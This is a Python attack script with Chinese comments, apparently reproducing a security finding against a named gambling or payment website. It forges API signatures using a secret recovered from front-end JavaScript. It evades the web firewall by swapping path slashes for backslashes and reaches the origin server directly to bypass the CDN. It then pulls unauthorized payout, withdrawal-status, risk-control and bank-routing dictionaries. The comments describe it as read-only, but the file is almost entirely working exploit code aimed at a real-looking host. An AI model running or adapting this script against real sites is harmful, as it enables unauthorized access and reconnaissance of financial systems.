#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""资金/出金类字典未授权读取（finding#143 复现裁剪版）
依赖同站 kb#784 的签名与绕 WAF 手法；本脚本只做只读字典采集，不发送任何出金请求。
"""
import hashlib, json, random, string, subprocess, time

HOST = "www.anbo1760.com"
IP   = "<源站IP>"            # 实测环境为 --resolve 直连源站，避免 CDN 边缘
KEY  = "<X-KK-APPKEY>"        # 前端 JS 还原
SEC  = "<REDACTED>"           # 前端 JS 还原的 secret，勿入库明文
SITE_ID = "4"

# 出金链路必查 dictCode（按依赖顺序）
PAYOUT_DICTS = [
    "payment_method",                 # 收款通道矩阵（本站 65 条）
    "withdraw_type", "member_withdraw_type", "withdrawal_method",   # 出款方式
    "finance_withdraw_status",        # 提款状态机 28000核实→28001风控→28002出款中→28003成功/28004拒绝
    "manual_withdrawal", "automatic_withdrawal", "speed_group",     # 出款会计科目 / U商上下分对倒
    "settlement_unit",                # 结算币种 CNY|USDT
    "agent_pay_status", "finance_agent_change",
    "control_third_service_check_type",  # 绑卡二要素核验
    "windcontrol_group",
]
BANK_CODE_DICTS = ["bank_code", "usdtmerchant_bank_code"]   # 全量字典里提取 → 银行路由码表


def _nc(n=16):
    return ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(n))


def _headers(body_str, token=""):
    nonce, ts = _nc(), str(int(time.time()))
    sign = hashlib.sha1(f"{body_str}|{nonce}|{ts}|{SEC}".encode()).hexdigest()
    return {
        "Content-Type": "application/json",
        "TB-SITE-ID": SITE_ID, "TB-CLIENT-TYPE": "web_s1", "TB-CLIENT-ORIGTYPE": "web",
        "TB-VERSION": "v1.0.1", "TB-UUID": "u-" + _nc(10), "TB-TOKEN": token,
        "SKKTW": "web", "QHUJK": "1",
        "X-KK-APPKEY": KEY, "X-KK-SVN": "3",
        "X-KK-NONCE": nonce, "X-KK-TIMESTAMP": ts, "X-KK-SIGN": sign,
    }


def _bypass(path):
    """'/api/...' → '/api\\...'（只换 /api 之后的分隔符）"""
    return "/api\\" + path[5:].replace("/", "\\")


def post(path, body, ip=IP):
    bj = json.dumps(body, separators=(',', ':'))      # 必须紧凑 JSON，否则签名不符
    cmd = ["curl", "-sk", "-m", "25", "--path-as-is",
           "--resolve", f"{HOST}:443:{ip}", "-X", "POST", f"https://{HOST}" + _bypass(path)]
    for k, v in _headers(bj).items():
        cmd += ["-H", f"{k}: {v}"]
    cmd += ["--data-binary", bj]
    return subprocess.run(cmd, capture_output=True, text=True).stdout


def collect(ip=IP):
    out = {}
    for dc in PAYOUT_DICTS:
        raw = post("/api/component/dict/dictType/v1/query", {"dictCode": dc}, ip)
        j = json.loads(raw) if raw.strip().startswith("{") else {"raw": raw}
        out[dc] = j
        n = len(j.get("data") or []) if isinstance(j.get("data"), list) else 0
        print(f"[{dc}] code={j.get('code')} items={n}")
    return out


def bank_mapping(ip=IP):
    """全量字典（约 787KB）→ 提取 bank_code / usdtmerchant_bank_code 唯一码表"""
    raw = post("/api/component/dict/dictType/v1/name/query", {}, ip)
    j = json.loads(raw)
    codes = set()
    for grp in j.get("data") or []:
        if isinstance(grp, dict):
            arr = grp.get("data") or grp.get("children") or []
            if isinstance(arr, list):
                for it in arr:
                    if isinstance(it, dict) and it.get("dictValue"):
                        codes.add(str(it["dictValue"]))
    return sorted(codes)


if __name__ == "__main__":
    collect()
    # print(len(bank_mapping()))

# 边界对照（证明只到配置层）：
#   POST /api\site\finance\withdraw\v6\newVal   -> {"code":10004,"msg":"Login failed, please login again"}
#   POST /api\site\finance\usdtDraw\v5\addVal   -> {"code":10004,...}
#   POST /api\admin\group\member\memberBanksInfo\v1\getBankPlainInfoById -> {"code":10901,...}